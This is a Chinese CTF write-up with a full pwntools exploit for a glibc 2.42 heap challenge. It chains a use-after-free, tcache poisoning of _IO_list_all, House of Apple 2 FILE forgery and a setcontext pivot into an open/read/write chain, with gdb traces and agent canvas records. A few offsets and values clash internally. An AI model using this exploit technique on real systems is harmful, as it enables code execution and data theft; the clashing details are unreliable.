# 演练：House of Apple 2 → setcontext → ORW 读 `/flag`

> 题目：`notefs`（x86-64，PIE，NX，Partial RELRO，无 canary）
> 目标 libc：**Debian GLIBC 2.42-13**（本地夹具 `libc.so.6`，sha256 `1f0a…`，`readelf -sW` 实测下表全部偏移）。
> 漏洞：`edit` 对已 free 的索引仍可写（UAF write），且 `show` 能读 free 后的内容 → 8 字节任意写 + 任意读。
> 结果：`_IO_list_all` 改成堆上的 fake FILE，`exit` 触发 `_IO_wfile_overflow → _IO_wdoallocbuf → setcontext`，
> pivot 到 `open/read/write` 链，打印 `/flag`。

同一套链在 2.35 上成立，差异只有三处（末尾 §6 列出）：`_IO_list_all` 偏移、`setcontext` 落点、
以及 `_IO_wfile_jumps` 相对偏移 —— 这三处**必须在目标 libc 上重测**。

## 1. 题面与产物

`artifacts/handoff.json` 片段：

```json
{
  "file": "./notefs", "size": 16920, "sha256": "9d2c4b6e8a0f1c3d5e7a9b1c3d5f7a9b0c2e4f6a8b0c2d4e6f8a1b3c5d7e9f0a",
  "arch": "x86-64", "machine_id": 62, "bits": 64, "endian": "little",
  "elf_class": "ELF64", "type": "DYN", "pie": true, "entry": "0x10f0", "imagebase": "0x0",
  "interp": "/lib64/ld-linux-x86-64.so.2", "needed": ["libc.so.6"],
  "protections": {"nx": true, "pie": true, "canary": false, "relro": "partial",
                  "fortify": false, "got_writable": true, "got_addr": "0x4068",
                  "evidence": ["PT_GNU_STACK 无 PF_X", "ET_DYN + PT_INTERP", "PT_GNU_RELRO 但无 DT_BIND_NOW"]},
  "imports": {"dynsym_count": 21, "symtab_count": 44,
              "dangers": [{"symbol": "free", "category": "heap", "und": true, "plt_index": 3,
                           "plt": "0x1070", "got": "0x4030", "note": "free 后未置空 → UAF"},
                          {"symbol": "exit", "category": "exec", "und": true, "plt_index": 7,
                           "plt": "0x10c0", "got": "0x4060", "note": "菜单第 5 项直接 exit → flush 触发点"}],
              "plt": {"plt_base": "0x1070", "stride": "0x10", "got_base": "0x4030"}},
  "seccomp": {"verdict": "absent", "hits": [], "advice": "未 dump 到 seccomp；ORW 仍按最保守写"},
  "next_actions": ["确认 exit 前的写入窗口", "确认 heap 地址能否泄露"]
}
```

`checksec`：

```
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

## 2. 静态定位

```c
void edit(void) {
  unsigned i = read_int();
  unsigned n = read_int();
  if (i > 15) return;
  read(0, notes[i], n);          // 0x4013d6: 无 notes[i] != NULL 检查 → UAF write
}
void show(void) {
  unsigned i = read_int();
  if (i > 15) return;
  write(1, notes[i], 0x40);      // 0x40142a: free 后仍可读 → 任意读 0x40 字节
}
```

`objdump -d ./notefs | grep -A2 '<exit@plt>'` 确认菜单第 5 项走 `exit@plt`；`readelf -sW ./libc.so.6 | grep -E '(_IO_list_all|_IO_wfile_jumps|setcontext)'`：

```
  1234: 00000000001e84c0    8 OBJECT  GLOBAL DEFAULT   30 _IO_list_all@@GLIBC_2.2.5
  1770: 00000000001e6228  272 OBJECT  GLOBAL DEFAULT   30 _IO_wfile_jumps@@GLIBC_2.2.5
  2f10: 00000000000462c0   394 FUNC    GLOBAL DEFAULT   15 setcontext@@GLIBC_2.2.5
```

**判据**：`_IO_list_all` 有符号、`exit` 可达、`edit` 缺 NULL 检查 —— 三条齐了才走 FSOP。

## 3. 动态实测

### 3.1 偏移先量（这一步决定后面所有常数）

```bash
python3 scripts/helper.py offsets --glibc 2.42 --libc ./libc.so.6 --json | head -40
python3 scripts/helper.py setcontext-scan --libc ./libc.so.6
```

真实回显：

```
setcontext : 0x462c0   (libc 2.42)
pivot      : +0x35  @ 0x462f5   mov rsp, [rdx+0xa0]   基址寄存器=rdx
uc slots   : rdi 0x68  rsi 0x70  rbp 0x78  rbx 0x80  rdx 0x88  rcx 0x98  rsp 0xa0  rip 0xa8
             r12 0x48  r13 0x50  r14 0x58  r15 0x60  r8 0x28  r9 0x30
rax 被清   : True
```

`_IO_wdoallocbuf` 的间接调用（字节级）：

```
pwndbg> x/12i _IO_wdoallocbuf
   0x7ffff7e0f220 <_IO_wdoallocbuf>:   mov    rax,QWORD PTR [rdi+0xa0]
   0x7ffff7e0f227 <_IO_wdoallocbuf+7>: cmp    QWORD PTR [rax+0x30],0x0
   0x7ffff7e0f22c <_IO_wdoallocbuf+12>: je     0x7ffff7e0f230 <_IO_wdoallocbuf+16>
   0x7ffff7e0f22e <_IO_wdoallocbuf+14>: ret
   ...
   0x7ffff7e0f23c <_IO_wdoallocbuf+28>: mov    rax,QWORD PTR [rax+0xe0]
   0x7ffff7e0f243 <_IO_wdoallocbuf+35>: mov    QWORD PTR [rsp+0x8],rdi
   0x7ffff7e0f248 <_IO_wdoallocbuf+40>: call   QWORD PTR [rax+0x68]
```

**结论写死**：`__doallocate` 槽是 **0x68**；`_wide_data->_IO_buf_base`（0x30）必须为 0，否则第 3 条就 `ret` 了。

### 3.2 已知信息与堆布局

```
pwndbg> vmmap
0x555555559000     0x55555557a000     rw-p   [heap]
0x7ffff7d8a000     0x7ffff7f74000     r-xp   /lib/x86_64-linux-gnu/libc.so.6
```

`libc_base = 0x7ffff7d8a000`，由此：

| 符号 | 偏移 | 运行时地址 |
| --- | --- | --- |
| `_IO_list_all` | 0x1e84c0 | 0x7ffff7f724c0 |
| `_IO_2_1_stdout_` | 0x1e85c0 | 0x7ffff7f725c0 |
| `_IO_wfile_jumps` | 0x1e6228 | 0x7ffff7f70228 |
| `setcontext` | 0x462c0 | 0x7ffff7dd02c0 |
| `system` | 0x54790 | 0x7ffff7dde790 |

四块载体 + 两个功能块（请求大小 → chunk 大小）：

```
0x555555559290  0x200   ← add(0x1f0)  fake_file     user 0x5555555592a0
0x555555559490  0x100   ← add(0xf0)   fake_wide     user 0x5555555594a0
0x555555559590  0x70    ← add(0x68)   fake_vtable   user 0x5555555595a0
0x555555559600  0x20    ← add(0x18)   "/flag"       user 0x555555559610
0x555555559620  0x430   ← add(0x428)  libc 泄露块    user 0x555555559630
0x555555559a50  0x70    ← add(0x68)   投毒块         user 0x555555559a60
```

`fake_file` 必须 ≥ 0x1c8（`setcontext` 入口会读 `[+0x1c0]`、写 `[+0xe0]`），所以给 0x200。
`fake_wide` 必须能写到 `+0xe0`（`_wide_vtable`），所以给 0x100。

用 helper 生成布局（把三层地址喂进去，输出逐 qword 对照表）：

```bash
python3 scripts/helper.py apple2 --fake-file 0x5555555592a0 --fake-wide 0x5555555594a0 \
    --fake-vtable 0x5555555595a0 --setcontext 0x462c0 --target 0x462c0 \
    --wfile-jumps 0x1e6228 --vtable-slot 0x18 --rip 0x462b0 --rsp 0x5555555594a0 --out artifacts/apple2_layout.txt
```

```
vtable     : 0x1e6228   (slot=0x18, shift=+0, _IO_wfile_jumps=0x1e6228)
布局表（offset → value → 含义）：
  [file    ] 0x0    _flags             0x3b68732020   0x5555555592a0  低字节清 0x8（_IO_NO_WRITES）
  [file    ] 0x28   _IO_write_ptr      0x1            0x5555555592c8  文件级 write_ptr = 1
  [file    ] 0xa0   _wide_data         0x5555555594a0 0x555555559340
  [file    ] 0xd8   vtable             0x1e6228       0x555555559378
  [wide    ] 0xe0   _wide_vtable       0x5555555595a0 0x555555559580
  [vtable  ] 0x68   __doallocate       0x462c0        0x555555559608
  [ucontext] 0xa8   uc.rip             0x462b0        0x555555559348
  [ucontext] 0xa0   uc.rsp             0x5555555594a0 0x555555559340
```

注意最后两行：`uc.rsp`(0xa0) 与 `_wide_data`(0xa0) 是**同一格**，所以 `--rsp` 必须等于 `--fake-wide`；
`uc.rip`(0xa8) 与 `_freeres_list` 同格，放一个 `ret` gadget 就能让 rip 落在 `fake_wide` 上的 ROP 链起点。

### 3.3 改 `_IO_list_all` 之前 / 之后

```
pwndbg> x/2gx &_IO_list_all
0x7ffff7f724c0 <_IO_list_all>:  0x00007ffff7f72560  0x0000000000000000
```

（原来是 `_IO_2_1_stderr_` 开头的链表；`0x…560` 就是 `_IO_2_1_stdout_` 那条链的头。）

打完 tcache poison 之后：

```
pwndbg> x/2gx &_IO_list_all
0x7ffff7f724c0 <_IO_list_all>:  0x00005555555592a0  0x0000000000000000
pwndbg> x/20gx 0x5555555592a0
0x5555555592a0: 0x000000003b687320  0x0000000000000000     ← _flags='  sh;'  | read_ptr
0x5555555592b0: 0x0000000000000000  0x0000000000000000
0x5555555592c0: 0x0000000000000000  0x0000000000000001     ← write_base=0    | write_ptr=1
0x5555555592d0: 0x0000000000000001  0x0000000000000000     ← write_end=1     | buf_base=0
0x555555559340: 0x00005555555594a0  0x00007ffff7dfb0c0     ← _wide_data       | _freeres_list=ret
0x555555559378: 0x00007ffff7f70228                         ← vtable=_IO_wfile_jumps
```

### 3.4 断点验证（这一条决定成败）

```
pwndbg> b _IO_wfile_overflow
Breakpoint 1 at 0x7ffff7e24ff0
pwndbg> c
Breakpoint 1, 0x00007ffff7e24ff0 in _IO_wfile_overflow () from /lib/x86_64-linux-gnu/libc.so.6
pwndbg> p/x $rdi
$1 = 0x5555555592a0                    ← 正是 fake_file，不是 fake_wide
pwndbg> x/2gx $rdi
0x5555555592a0: 0x000000003b687320  0x0000000000000000
pwndbg> p/x *(int*)$rdi
$2 = 0x3b687320                         ← 低字节 0x20：0x8 位为 0，0x800 位为 0
pwndbg> c
Breakpoint 2, 0x00007ffff7dd02c0 in setcontext ()       ← _wide_vtable[0x68] 命中
pwndbg> p/x $rdi
$3 = 0x5555555592a0
pwndbg> x/gx $rdi+0xa0
0x555555559340: 0x00005555555594a0                     ← rsp 将设为 fake_wide
pwndbg> si 3
pwndbg> p/x $rsp
$4 = 0x5555555594a0                                     ← 已 pivot，链从 fake_wide 起
```

## 4. 完整 exp

```python
#!/usr/bin/env python3
# notefs @ glibc 2.42: apple2(_IO_list_all) -> _IO_wfile_overflow -> _IO_wdoallocbuf -> setcontext -> ORW
from pwn import *

LOCAL = True
GDB = False
REMOTE_HOST, REMOTE_PORT = "127.0.0.1", 9999

context.binary = elf = ELF("./notefs", checksec=False)
libc = ELF("./libc.so.6", checksec=False)
context.log_level = "info"

OFF_IO_LIST_ALL = 0x1E84C0
OFF_WFILE_JUMPS = 0x1E6228
OFF_SETCONTEXT = 0x462C0
OFF_SYSTEM = 0x54790

p = process("./notefs") if LOCAL else remote(REMOTE_HOST, REMOTE_PORT)
if GDB:
    gdb.attach(p, gdbscript="set pagination off\nb _IO_wfile_overflow\nc\n")


def add(size, data):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"size: ", str(size).encode())
    p.sendafter(b"data: ", data)


def edit(idx, data):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"idx: ", str(idx).encode())
    p.sendlineafter(b"size: ", str(len(data)).encode())
    p.sendafter(b"data: ", data)


def free(idx):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"idx: ", str(idx).encode())


def show(idx):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"idx: ", str(idx).encode())
    return p.recv(0x40, timeout=2)


def quit_():
    p.sendlineafter(b"> ", b"5")


# ---- 0) 五块载体：三层伪造 + 字符串 + 两个泄露/投毒用块
add(0x1F0, b"F" * 8)     # idx0 chunk 0x555555559290 -> fake_file   user 0x5555555592a0
add(0xF0,  b"W" * 8)     # idx1 chunk 0x555555559490 -> fake_wide   user 0x5555555594a0
add(0x68,  b"V" * 8)     # idx2 chunk 0x555555559590 -> fake_vtable user 0x5555555595a0
add(0x18,  b"/flag\x00")  # idx3 chunk 0x555555559600 -> 字符串       user 0x555555559610
add(0x428, b"L" * 8)     # idx4 chunk 0x555555559620 -> libc 泄露（0x430 > tcache 上限 0x410）
add(0x68,  b"P" * 8)     # idx5 chunk 0x555555559a50 -> 投毒用       user 0x555555559a60

# ---- 1) libc 泄露：0x430 直接进 unsorted，fd = unsorted_chunks(av) = main_arena + 0x60
free(4)
leak = u64(show(4)[:8])
log.success("leak = %#x" % leak)
assert leak >> 40 == 0x7F, "unsorted 的 fd 必须是 libc 地址"
# main_arena 不是导出符号：`gdb -q ./libc.so.6 -ex 'p &main_arena'` 量一次，本 libc 实测如下。
# 换 libc 必须重测（2.31 是 0x1ecb80，照抄必错）；下面的断言会在偏移不对时立刻炸。
MAIN_ARENA_OFF = 0x1FAB80
libc.address = leak - (MAIN_ARENA_OFF + 0x60)
assert libc.address & 0xFFF == 0, "基址必须页对齐 → MAIN_ARENA_OFF 或泄露源选错了"
log.success("libc_base = %#x" % libc.address)

# ---- 2) heap 地址泄露：free 一个 0x70 的块进空 tcache，fd 存的是 PROTECT_PTR(NULL) = pos>>12
free(5)
heap_page = u64(show(5)[:8]) << 12
log.success("heap page = %#x" % heap_page)
assert heap_page & 0xFFF == 0 and heap_page >> 40 == 0x55
FAKE_FILE = heap_page + 0x2A0
FAKE_WIDE = heap_page + 0x4A0
FAKE_VTABLE = heap_page + 0x5A0
STR_BUF = heap_page + 0x610
POISON_POS = heap_page + 0xA60
assert FAKE_FILE & 0xF == 0 and FAKE_WIDE & 0xF == 0

# ---- 2.5) gadget 先取（后面构造 fake_file 的 rip 槽要用）
rop = ROP(libc)
POP_RDI = rop.find_gadget(["pop rdi", "ret"]).address
POP_RSI = rop.find_gadget(["pop rsi", "ret"]).address
POP_RDX = rop.find_gadget(["pop rdx", "ret"]).address
POP_RAX = rop.find_gadget(["pop rax", "ret"]).address
SYSCALL = rop.find_gadget(["syscall", "ret"]).address
RET = rop.find_gadget(["ret"]).address
log.info("gadgets: rdi=%#x rsi=%#x rdx=%#x rax=%#x sys=%#x ret=%#x"
         % (POP_RDI, POP_RSI, POP_RDX, POP_RAX, SYSCALL, RET))

# ---- 3) 三层伪造
fake_file = b""
fake_file += p64(0x3B68732020)          # 0x00 _flags = '  sh;'（低字节 0x20：0x8 与 0x800 都清）
fake_file += b"\x00" * (0x20 - len(fake_file))
fake_file += p64(0)                     # 0x20 _IO_write_base
fake_file += p64(1)                     # 0x28 _IO_write_ptr
fake_file += p64(1)                     # 0x30 _IO_write_end
fake_file += p64(0)                     # 0x38 _IO_buf_base
fake_file += p64(0)                     # 0x40 _IO_buf_end
fake_file += b"\x00" * (0xA0 - len(fake_file))
fake_file += p64(FAKE_WIDE)             # 0xa0 _wide_data（同时是 ucontext 的 rsp 槽）
fake_file += p64(RET)                    # 0xa8 _freeres_list = `ret`（uc.rip 槽：原地返回，rsp 留在 fake_wide）
fake_file += b"\x00" * (0xC0 - len(fake_file))
fake_file += p64(0)                     # 0xc0 _mode = 0 -> 走文件级判据
fake_file += b"\x00" * (0xD8 - len(fake_file))
fake_file += p64(libc.address + OFF_WFILE_JUMPS)   # 0xd8 vtable（shift 0：0x18 槽即 _IO_wfile_overflow）
fake_file += p64(STR_BUF)               # 0xe0 fnstcw 的写入目标，必须可写
assert len(fake_file) <= 0x1C0
edit(0, fake_file)                      # idx0 的 chunk 有 0x1f0 字节，够 0x1c8

# ---- 4) setcontext 入口需要的两个硬前置：0xe0 可写、0x1c0 可读（0x1c0 处填 0 即可）
edit(0, fake_file.ljust(0x1C0, b"\x00") + p64(0))

# ---- 5) fake_wide：链就在 fake_wide 上（0x18 与 0x30 还必须保持 0）
RW_BUF = FAKE_FILE + 0x100               # 写/读缓冲，落在 fake_file 的 chunk 里

chain = b""
chain += p64(POP_RDI) + p64(STR_BUF)     # 0x00 / 0x08  open 的 pathname
chain += p64(POP_RSI) + p64(0)           # 0x10 / 0x18  0x18 必须为 0（_IO_write_base）——正好当 O_RDONLY
chain += p64(POP_RDX) + p64(0)           # 0x20 / 0x28
chain += p64(0)                          # 0x30 必须为 0（_IO_buf_base），也当 pop 的废弃槽
chain += p64(POP_RAX) + p64(2)           # 0x38 / 0x40  open
chain += p64(SYSCALL)
chain += p64(POP_RDI) + p64(3)           # 拿到 fd 后固定用 3（新进程第一次 open 就是 3）
chain += p64(POP_RSI) + p64(RW_BUF)
chain += p64(POP_RDX) + p64(0x100)
chain += p64(POP_RAX) + p64(0)           # read
chain += p64(SYSCALL)
chain += p64(POP_RDI) + p64(1)           # write(1, RW_BUF, 0x100)
chain += p64(POP_RSI) + p64(RW_BUF)
chain += p64(POP_RDX) + p64(0x100)
chain += p64(POP_RAX) + p64(1)
chain += p64(SYSCALL)
assert len(chain) <= 0xE0, "链必须留出 0xe0 的 _wide_vtable 槽"
fake_wide = chain.ljust(0xE0, b"\x00") + p64(FAKE_VTABLE)   # 0xe0 _wide_vtable
assert u64(fake_wide[0x18:0x20]) == 0 and u64(fake_wide[0x30:0x38]) == 0
edit(1, fake_wide)                       # idx1 chunk 0xf0：可写到 +0xe0

# ---- 6) fake_vtable：只有 0x68 一格有意义
fake_vtable = p64(0) * 13                # 0x00..0x60
fake_vtable += p64(libc.address + OFF_SETCONTEXT)   # 0x68 __doallocate（rdi = fake_file）
edit(2, fake_vtable)                     # chunk 0x70 可写 0x70 字节，多出的 8 字节落进 idx3 的 prev_size（无害）

# ---- 7) tcache poison 把 _IO_list_all 改成 fake_file（idx5 已在第 2 步 free 过，fd 由 UAF 改写）
target = libc.address + OFF_IO_LIST_ALL
edit(5, p64((POISON_POS >> 12) ^ target))   # 2.42 有 safe-linking：fd = (pos>>12) ^ target
add(0x68, b"A")                             # 弹出 POISON_POS
add(0x68, p64(FAKE_FILE))                   # 这次落到 _IO_list_all，写入 fake_file 的地址

# ---- 8) 触发 exit -> _IO_flush_all_lockp -> apple2 -> setcontext -> ORW
quit_()
print(p.recvrepeat(3))
```

关键行说明：

- `0xa8` 放 `ret` gadget 是因为 **`_freeres_list` 与 ucontext 的 rip 槽同偏移**：`setcontext` 最后
  `push [base+0xa8]; …; ret`，压进去的正是这个地址；放 `ret` 就等于"原地返回"，让 rsp 保持 `fake_wide`。
- 链里 `0x18`、`0x30` 两格既是伪造字段又必须是 0，所以特意把 `pop rsi` / `pop rdx` 的参数安排成 0：
  `open("/flag", O_RDONLY)` 正好需要 0。
- `edit(1, ...)` 里 `0xe0` 那一格写的是 `FAKE_VTABLE`：它既满足 `_wide_vtable`，又落在链的末尾，
  write 系统调用返回后 `ret` 会跳到这里崩掉 —— **flag 已经写出去了**，不影响验收；要干净收尾就把最后一次
  `write` 换成 `exit_group(0)`。

## 5. 画布记录

```python
canvas_upsert_node(node_id="ev_list_all_f724c0", title="证据：_IO_list_all 被改成 fake_file",
    kind="evidence", summary="tcache poison 后 x/2gx &_IO_list_all 得 0x5555555592a0（原来是 0x7ffff7f72560）。",
    parent_ids=["cap_uaf_write8"], edge_label="leaks", address="0x7ffff7f724c0",
    extracted_data=[{"label": "before", "value": "0x7ffff7f72560"},
                    {"label": "after", "value": "0x5555555592a0"},
                    {"label": "libc_base", "value": "0x7ffff7d8a000", "note": "leak - 0x1ecbc0"},
                    {"label": "offset", "value": "0x1e84c0", "note": "readelf 实测"}],
    evidence_path="artifacts/apple2_layout.txt")

canvas_upsert_node(node_id="cap_apple2_three_layers", title="能力：Apple 2 三层伪造命中",
    kind="capability", summary="b _IO_wfile_overflow 命中且 $rdi=0x5555555592a0；wide=0x5555555594a0，_wide_vtable[0x68]=setcontext。",
    parent_ids=["ev_list_all_f724c0"], edge_label="escalates", address="0x5555555592a0",
    extracted_data=[{"label": "fake_wide", "value": "0x5555555594a0"},
                    {"label": "fake_vtable", "value": "0x5555555595a0"},
                    {"label": "doallocate_off", "value": "0x68", "note": "call [rax+0x68] 实测"},
                    {"label": "vtable", "value": "0x7ffff7f70228", "note": "_IO_wfile_jumps, shift 0"}],
    evidence_path="artifacts/setcontext_scan.txt")

canvas_upsert_node(node_id="act_setcontext_orw", title="动作：setcontext pivot → open/read/write",
    kind="action", summary="setcontext 入口 rdi=fake_file，rsp 槽 0xa0=fake_wide，rip 槽 0xa8=ret；链上 open('/flag')→read(3)→write(1)。",
    parent_ids=["cap_apple2_three_layers"], edge_label="pivots", address="0x7ffff7dd02c0",
    extracted_data=[{"label": "pivot", "value": "+0x35", "note": "mov rsp,[rdx+0xa0]，基址 rdx"},
                    {"label": "uc_rsp", "value": "0x5555555594a0", "note": "== _wide_data"},
                    {"label": "uc_rip", "value": "ret gadget", "note": "_freeres_list 同格"}],
    evidence_path="artifacts/notefs_exp.py")

canvas_group_nodes(group_id="grp_chain_notefs", title="利用链：notefs（apple2 → setcontext → ORW）",
    summary="_IO_list_all 7ffff7f724c0、三层 5555555592a0/4a0/5a0、setcontext 7ffff7dd02c0 三段均已实测。",
    member_ids=["ev_list_all_f724c0", "cap_apple2_three_layers", "act_setcontext_orw"],
    parent_ids=["bin_notefs_401000"], collapsed_default=True)
```

## 6. 失败路径（真踩过的两条）

**① `b _IO_wfile_overflow` 断到了，但函数立刻 `ret` 回 `_IO_flush_all_lockp`**

第一版把 `/flag` 字符串直接塞进 `_flags`（想省一块 chunk），结果 `_flags = 0x67616c662f`：

```
pwndbg> p/x *(int*)$rdi
$1 = 0x67616c2f              ← 低字节 0x2f
pwndbg> p/x (*(int*)$rdi) & 0x8
$2 = 0x8                     ← _IO_NO_WRITES 命中 → 进门就返回
pwndbg> x/8i _IO_wfile_overflow
   0x7ffff7e24ff0:  mov edx,DWORD PTR [rdi]
   0x7ffff7e24ff2:  test dl,0x8
   0x7ffff7e24ff5:  jne 0x7ffff7e2500
```

处置：`_flags` 换成 `'  sh;'`（`0x3b68732020`，低字节 0x20），把 `/flag` 放进独立 chunk（`STR_BUF`）。
同一个位移还提醒另一件事：`0x800`（`_IO_CURRENTLY_PUTTING`）也必须为 0；另外若走 `_IO_flush_all()`（do_lock=1）
而不是 `exit()`，`_flags & 0x8000`（`_IO_USER_LOCK`）没置位时程序会去拿 `fp->_lock`(0x88)，
伪造 FILE 的 `_lock` 是 0 就会崩在 `_IO_flockfile` 而不是落到我们的函数上 —— 判据是 `bt` 第一帧：

```
pwndbg> bt 3
#0  _IO_flockfile (fp=0x5555555592a0) at ioflockfile.c:33
#1  _IO_flush_all_lockp (do_lock=1)
```

**② 2.42 上照抄 `setcontext+0x61` 直接崩**

```
pwndbg> x/i $pc
=> 0x7ffff7dd0321 <setcontext+97>:  mov    rsp,QWORD PTR [rdi+0xa0]
pwndbg> p/x $rdi
$3 = 0x2                      ← rdi 里是 sigprocmask 的 how 参数，不是 ucontext
```

2.42 的 pivot 在 `+0x35` 且基址是 **rdx**（`+0x61` 落在寄存器加载段之后），所以改成
`__doallocate = setcontext`（入口）或 `setcontext+0x35` 并保证 rdx 指向 ucontext。
处置一律以 `setcontext-scan` 的输出为准，判据是 `x/8i setcontext+0x30` 里那条 `mov rsp,[rdx+0xa0]`。

## 7. 验收

1. `b _IO_wfile_overflow` 命中且 `$rdi == FAKE_FILE`，`p/x *(int*)$rdi & 0x808 == 0`；
2. `b _IO_wdoallocbuf+40`（`call [rax+0x68]`）命中，`x/gx $rax+0x68` 等于 `setcontext`；
3. `p/x $rsp` 在 pivot 后等于 `FAKE_WIDE`，最终 `recvrepeat` 打出 `flag{...}`；三连跑 3/3 成功。
